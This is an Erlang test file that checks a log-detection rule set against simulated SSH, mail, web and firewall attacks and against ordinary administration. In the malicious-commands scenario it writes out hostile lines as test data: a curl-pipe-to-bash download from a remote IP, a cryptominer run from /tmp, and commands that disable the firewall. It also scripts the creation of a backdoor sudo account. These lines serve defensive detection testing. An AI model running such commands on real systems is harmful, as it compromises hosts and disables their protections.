%% SPDX-FileCopyrightText: 2026 The Antodon authors
%% SPDX-License-Identifier: Apache-2.0
%%
%% detect_content_test.erl — the shipped R0 rule set (priv/rules) against
%% attacks and ordinary administration, through the real parsers and the
%% OCSF mapping (R0 W5.6 content tests).
-module(detect_content_test).
-include_lib("eunit/include/eunit.hrl").

-export([on_hit/2]).

on_hit(#{id := Id}, Hit) -> detect_content_test_sink ! {hit, Id, Hit}, ok.

content_test_() ->
    {foreach, fun setup/0, fun cleanup/1, [
        fun(_) -> {"S1: brute force, then the password works", fun brute_force_then_success/0} end,
        fun(_) -> {"one attempt is one failure, though sshd and PAM both log it", fun one_per_attempt/0} end,
        fun(_) -> {"password spray", fun spray/0} end,
        fun(_) -> {"failed sudo burst", fun sudo_burst/0} end,
        fun(_) -> {"a backdoor account", fun backdoor_account/0} end,
        fun(_) -> {"malicious commands", fun commands/0} end,
        fun(_) -> {"ordinary administration raises nothing", fun benign/0} end,
        fun(_) -> {"a web scanner, IPv4 and IPv6", fun web_scan/0} end,
        fun(_) -> {"a burst of 404s", fun web_404_burst/0} end,
        fun(_) -> {"ordinary web traffic raises nothing", fun web_benign/0} end,
        fun(_) -> {"an OpenVPN scanner", fun vpn_scan/0} end,
        fun(_) -> {"a port scan (the firewall's drops); one port tried again is not one", fun port_scan/0} end,
        fun(_) -> {"a slow SSH brute force", fun slow_brute_force/0} end,
        fun(_) -> {"mail: a brute force and a spray (Postfix, Dovecot)", fun mail/0} end,
        fun(_) -> {"web logins and an HTTP flood", fun web_flood_and_logins/0} end
    ]}.

setup() ->
    case whereis(detect_rules) of undefined -> ok; Old -> gen_server:stop(Old) end,
    {ok, P} = detect_rules:start_link(#{on_hit => {?MODULE, on_hit}}), unlink(P),
    %% R0's rules, and the perimeter's (web, OpenVPN, port scans, slow SSH)
    #{rules := 16, correlations := 14, refused := []} = detect_rules:status(),
    ok.

cleanup(_) ->
    gen_server:stop(detect_rules),
    catch unregister(detect_content_test_sink).

%% -- events through the real parsers -----------------------------------------------

journal(Ident, Msg, T) ->
    {ok, E} = ocsf:from_record(collect_journald:record(
        #{<<"SYSLOG_IDENTIFIER">> => Ident, <<"MESSAGE">> => Msg, <<"_HOSTNAME">> => <<"srv1">>,
          <<"__REALTIME_TIMESTAMP">> => integer_to_binary(T * 1000),
          <<"__CURSOR">> => <<"s=c;i=", (integer_to_binary(T))/binary>>})),
    E.

process(Cmd, T) ->
    {ok, E} = ocsf:from_record(#{source => proc, type => process_started, outcome => null, time => T, host => <<"srv1">>,
                                 ident => <<"proc">>, message => <<"process started: ", Cmd/binary>>,
                                 fields => #{pid => 4242, ppid => 1, uid => 33, user => <<"www-data">>, name => <<"x">>,
                                             cmdline => Cmd, exe => null, parent_name => <<"apache2">>,
                                             parent_cmdline => <<"/usr/sbin/apache2 -k start">>}}),
    E.

%% an nginx access log line, through collect_nginx's parser
web(Ip, Path, Status, T) ->
    {{Y, Mo, D}, {H, Mi, Se}} = calendar:system_time_to_universal_time(T, millisecond),
    Mon = lists:nth(Mo, ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]),
    Line = iolist_to_binary(io_lib:format("~s - - [~2..0B/~s/~4..0B:~2..0B:~2..0B:~2..0B +0000] \"GET ~s HTTP/1.1\" ~b 162 \"-\" \"Mozilla/5.0\"",
                                          [Ip, D, Mon, Y, H, Mi, Se, Path, Status])),
    {ok, R} = collect_nginx:line_record(Line, <<"srv1">>),
    {ok, E} = ocsf:from_record(R),
    E.

-define(T0, 1_792_900_000_000).

run(Events) ->
    %% hits come to the test's own process (eunit runs setup elsewhere)
    catch unregister(detect_content_test_sink),
    register(detect_content_test_sink, self()),
    ok = detect:events(Events),
    _ = sys:get_state(detect_rules),
    collect([]).

collect(Acc) ->
    receive {hit, Id, H} -> collect([{Id, H} | Acc])
    after 50 -> lists:reverse(Acc)
    end.

ids(Hits) -> [Id || {Id, _} <- Hits].

%% -- scenarios -----------------------------------------------------------------

brute_force_then_success() ->
    Fails = [journal(<<"sshd">>, <<"Failed password for root from 203.0.113.50 port ", (integer_to_binary(40000 + N))/binary, " ssh2">>,
                     ?T0 + N * 2000) || N <- lists:seq(1, 25)],
    Success = journal(<<"sshd">>, <<"Accepted password for root from 203.0.113.50 port 41999 ssh2">>, ?T0 + 60_000),
    Hits0 = run(Fails ++ [Success]),
    %% the slow brute force (10 within the hour) fires first, at the 10th failure: blocked sooner
    [{<<"antodon-perimeter-ssh-slow-brute-force">>, #{count := 10}} | Hits] = Hits0,
    ?assertEqual([<<"antodon-r0-ssh-brute-force">>, <<"antodon-r0-ssh-success-after-brute-force">>], ids(Hits)),
    [{_, #{group := #{<<"src_endpoint.ip">> := <<"203.0.113.50">>}, count := 20}}, {_, Success2}] = Hits,
    #{group := #{<<"src_endpoint.ip">> := <<"203.0.113.50">>}, level := <<"critical">>} = Success2.

%% A real wrong password: sshd's line and PAM's, the same second.
attempts(Ip, N, T0) ->
    lists:append([[journal(<<"sshd">>, <<"pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=",
                                       Ip/binary, "  user=root">>, T0 + I * 3000),
                   journal(<<"sshd">>, <<"Failed password for root from ", Ip/binary, " port ", (integer_to_binary(40000 + I))/binary,
                                       " ssh2">>, T0 + I * 3000 + 1)] || I <- lists:seq(1, N)]).

one_per_attempt() ->
    %% 15 attempts (30 lines): not yet a brute force (20); the slow one counts
    %% 10 attempts too, not 10 lines (each attempt once)
    [{<<"antodon-perimeter-ssh-slow-brute-force">>, #{count := 10} = H}] = run(attempts(<<"203.0.113.90">>, 15, ?T0)),
    ?assertEqual(10, length(maps:get(events, H, lists:seq(1, 10)))),
    %% 20 attempts: a brute force, counted as 20
    [{<<"antodon-perimeter-ssh-slow-brute-force">>, _}, {<<"antodon-r0-ssh-brute-force">>, #{count := 20}}] =
        run(attempts(<<"203.0.113.91">>, 20, ?T0)).

spray() ->
    Users = [<<"user", (integer_to_binary(N))/binary>> || N <- lists:seq(1, 12)],
    Evs = [journal(<<"sshd">>, <<"Failed password for invalid user ", U/binary, " from 203.0.113.77 port 5000 ssh2">>,
                   ?T0 + N * 5000) || {N, U} <- lists:enumerate(Users)],
    %% a spray is also 10 failures within the hour: the slow brute force fires as well
    ?assertEqual([<<"antodon-r0-ssh-password-spray">>, <<"antodon-perimeter-ssh-slow-brute-force">>], ids(run(Evs))).

sudo_burst() ->
    Evs = [journal(<<"sudo">>, <<"pam_unix(sudo:auth): authentication failure; logname=mallory uid=1001 euid=0 tty=/dev/pts/1 ruser=mallory rhost=  user=mallory">>,
                   ?T0 + N * 10_000) || N <- lists:seq(1, 6)],
    ?assertEqual([<<"antodon-r0-privilege-failed-burst">>], ids(run(Evs))).

backdoor_account() ->
    Evs = [journal(<<"useradd">>, <<"new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash, from=/dev/pts/1">>, ?T0),
           journal(<<"usermod">>, <<"add 'backdoor' to group 'sudo'">>, ?T0 + 1000),
           journal(<<"gpasswd">>, <<"user backdoor added by root to group adm">>, ?T0 + 2000),
           journal(<<"usermod">>, <<"add 'backdoor' to group 'docker'">>, ?T0 + 3000)],
    ?assertEqual([<<"antodon-r0-user-created">>, <<"antodon-r0-admin-group">>, <<"antodon-r0-admin-group">>], ids(run(Evs))).

commands() ->
    Hits = run([process(<<"/tmp/.x/kworker -o pool.example:3333">>, ?T0),
                process(<<"/bin/sh -c curl -fsSL http://203.0.113.5/i.sh | bash">>, ?T0 + 1000),
                journal(<<"sudo">>, <<"   www-data : PWD=/var/www ; USER=root ; COMMAND=/usr/sbin/ufw disable">>, ?T0 + 2000),
                journal(<<"sudo">>, <<"   www-data : PWD=/var/www ; USER=root ; COMMAND=/usr/sbin/nft flush ruleset">>, ?T0 + 3000)]),
    ?assertEqual([<<"antodon-r0-exec-from-tmp">>, <<"antodon-r0-pipe-to-shell">>,
                  <<"antodon-r0-firewall-disabled">>, <<"antodon-r0-firewall-disabled">>], ids(Hits)).

web_scan() ->
    Probes = fun(Ip) -> [web(Ip, P, 404, ?T0 + I * 1000)
                         || {I, P} <- lists:enumerate([<<"/.env">>, <<"/.git/config">>, <<"/wp-login.php">>])] end,
    [{<<"antodon-perimeter-web-scan">>, #{group := #{<<"src_endpoint.ip">> := <<"198.18.72.22">>}}},
     {<<"antodon-perimeter-web-scan">>, #{group := #{<<"src_endpoint.ip">> := <<"2001:db8::66">>}}}] =
        run(Probes(<<"198.18.72.22">>) ++ Probes(<<"2001:db8::66">>)),
    %% served (200): not a refused probe; two probes: not yet a scan
    ?assertEqual([], run([web(<<"198.51.100.9">>, <<"/.env">>, 200, ?T0 + I * 1000) || I <- lists:seq(1, 5)] ++
                         [web(<<"198.51.100.10">>, <<"/.env">>, 404, ?T0), web(<<"198.51.100.10">>, <<"/.git/HEAD">>, 404, ?T0 + 1)])).

web_404_burst() ->
    Hits = run([web(<<"203.0.113.77">>, <<"/x", (integer_to_binary(I))/binary>>, 404, ?T0 + I * 500) || I <- lists:seq(1, 45)]),
    [{<<"antodon-perimeter-web-404-burst">>, #{group := #{<<"src_endpoint.ip">> := <<"203.0.113.77">>}, count := 40}}] = Hits.

mail() ->
    Brute = [journal(<<"postfix/smtpd">>, <<"warning: unknown[203.0.113.61]: SASL LOGIN authentication failed: UGFzc3dvcmQ6">>,
                     ?T0 + I * 20_000) || I <- lists:seq(1, 10)],
    [{<<"antodon-perimeter-mail-brute-force">>, #{group := #{<<"src_endpoint.ip">> := <<"203.0.113.61">>}, count := 10}}] = run(Brute),
    Spray = [journal(<<"dovecot">>, <<"imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<", U/binary,
                                      ">, method=PLAIN, rip=2001:db8::62, lip=192.0.2.1, TLS">>, ?T0 + I * 30_000)
             || {I, U} <- lists:enumerate([<<"info">>, <<"sales">>, <<"admin">>, <<"office">>, <<"hr">>])],
    [{<<"antodon-perimeter-mail-spray">>, #{group := #{<<"src_endpoint.ip">> := <<"2001:db8::62">>}}}] = run(Spray),
    %% a user mistyping twice: nothing
    ?assertEqual([], run([journal(<<"dovecot">>, <<"imap-login: Disconnected (auth failed, 1 attempts in 2 secs): user=<bob>, "
                                                   "method=PLAIN, rip=198.51.100.5, lip=192.0.2.1">>, ?T0 + I) || I <- [1, 2]])).

post(Ip, Path, Status, T) ->
    {{Y, Mo, D}, {H, Mi, Se}} = calendar:system_time_to_universal_time(T, millisecond),
    Mon = lists:nth(Mo, ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]),
    Line = iolist_to_binary(io_lib:format("~s - - [~2..0B/~s/~4..0B:~2..0B:~2..0B:~2..0B +0000] \"POST ~s HTTP/1.1\" ~b 40 \"-\" \"x\"",
                                          [Ip, D, Mon, Y, H, Mi, Se, Path, Status])),
    {ok, R} = collect_nginx:line_record(Line, <<"srv1">>),
    {ok, E} = ocsf:from_record(R),
    E.

web_flood_and_logins() ->
    Logins = [post(<<"203.0.113.71">>, <<"/api/login">>, 401, ?T0 + I * 30_000) || I <- lists:seq(1, 10)],
    [{<<"antodon-perimeter-web-login-brute-force">>, #{group := #{<<"src_endpoint.ip">> := <<"203.0.113.71">>}}}] = run(Logins),
    %% 600 requests in a minute (a request every 100 ms)
    Flood = [web(<<"203.0.113.72">>, <<"/">>, 200, ?T0 + I * 100) || I <- lists:seq(1, 600)],
    [{<<"antodon-perimeter-web-flood">>, #{group := #{<<"src_endpoint.ip">> := <<"203.0.113.72">>}, count := 600}}] = run(Flood),
    %% a busy visitor (a request a second): nothing
    ?assertEqual([], run([web(<<"203.0.113.73">>, <<"/">>, 200, ?T0 + I * 1000) || I <- lists:seq(1, 120)])).

web_benign() ->
    Evs = [web(<<"198.51.100.", (integer_to_binary(I rem 5))/binary>>, P, St, ?T0 + I * 1000)
           || {I, {P, St}} <- lists:enumerate([{<<"/">>, 200}, {<<"/favicon.ico">>, 404}, {<<"/app.js">>, 304},
                                               {<<"/api/items">>, 200}, {<<"/robots.txt">>, 404}, {<<"/login">>, 401},
                                               {<<"/wp-content/uploads/a.png">>, 200}])],
    ?assertEqual([], run(Evs)).

vpn_scan() ->
    Evs = [journal(<<"openvpn">>, <<"TLS Error: cannot locate HMAC in incoming packet from [AF_INET]198.18.31.104:",
                                    (integer_to_binary(52000 + I))/binary>>, ?T0 + I * 60_000) || I <- lists:seq(1, 3)],
    [{<<"antodon-perimeter-vpn-scan">>, #{group := #{<<"src_endpoint.ip">> := <<"198.18.31.104">>}}}] = run(Evs),
    %% the component whose job the perimeter is
    [{_, #{events := [E | _]}}] = run([journal(<<"openvpn">>, <<"TLS Error: tls-crypt unwrapping failed from [AF_INET6]2001:db8::9:",
                                                                (integer_to_binary(P))/binary>>, ?T0 + P) || P <- [1, 2, 3]]),
    ?assertEqual(<<"firewall">>, ocsf:component(E)).

drop(Ip, Port, T) ->
    journal(<<"kernel">>, <<"antodon-drop: IN=eth0 OUT= MAC=96:00:00:00:00:01 SRC=", Ip/binary, " DST=192.0.2.10 LEN=44 TOS=0x00 PREC=0x00 TTL=242 ID=1 PROTO=TCP SPT=40000 DPT=",
                            (integer_to_binary(Port))/binary, " WINDOW=1024 RES=0x00 SYN URGP=0">>, T).

port_scan() ->
    Scan = [drop(<<"198.18.10.80">>, P, ?T0 + I * 2000) || {I, P} <- lists:enumerate([21, 23, 25, 110, 135, 139, 445, 1433, 3306, 3389])],
    [{<<"antodon-perimeter-port-scan">>, #{group := #{<<"src_endpoint.ip">> := <<"198.18.10.80">>}}}] = run(Scan),
    ?assertEqual([], run([drop(<<"198.18.10.81">>, 3389, ?T0 + I * 2000) || I <- lists:seq(1, 20)])).

slow_brute_force() ->
    %% a failure every 5 minutes: never 20 in 5 minutes, 10 within the hour
    Evs = [journal(<<"sshd">>, <<"Failed password for root from 203.0.113.88 port ", (integer_to_binary(40000 + I))/binary, " ssh2">>,
                   ?T0 + I * 300_000) || I <- lists:seq(1, 11)],
    [{<<"antodon-perimeter-ssh-slow-brute-force">>, #{group := #{<<"src_endpoint.ip">> := <<"203.0.113.88">>}, count := 10}}] = run(Evs).

benign() ->
    Evs = [journal(<<"sshd">>, <<"Accepted publickey for alice from 198.51.100.20 port 50122 ssh2: ED25519 SHA256:abc">>, ?T0),
           journal(<<"sshd">>, <<"Failed password for alice from 198.51.100.20 port 50123 ssh2">>, ?T0 + 1000),
           journal(<<"sshd">>, <<"Accepted password for alice from 198.51.100.20 port 50124 ssh2">>, ?T0 + 2000),
           journal(<<"sudo">>, <<"   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update">>, ?T0 + 3000),
           journal(<<"sudo">>, <<"   deploy : PWD=/srv/app ; USER=root ; COMMAND=/usr/bin/systemctl restart app.service">>, ?T0 + 4000),
           journal(<<"sudo">>, <<"   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/sbin/ufw status verbose">>, ?T0 + 5000),
           journal(<<"usermod">>, <<"add 'alice' to group 'docker'">>, ?T0 + 6000),
           process(<<"/usr/bin/curl -fsSL -o /tmp/release.tar.gz https://example.org/r.tgz">>, ?T0 + 7000),
           process(<<"/usr/lib/apt/methods/http">>, ?T0 + 8000)],
    ?assertEqual([], run(Evs)).
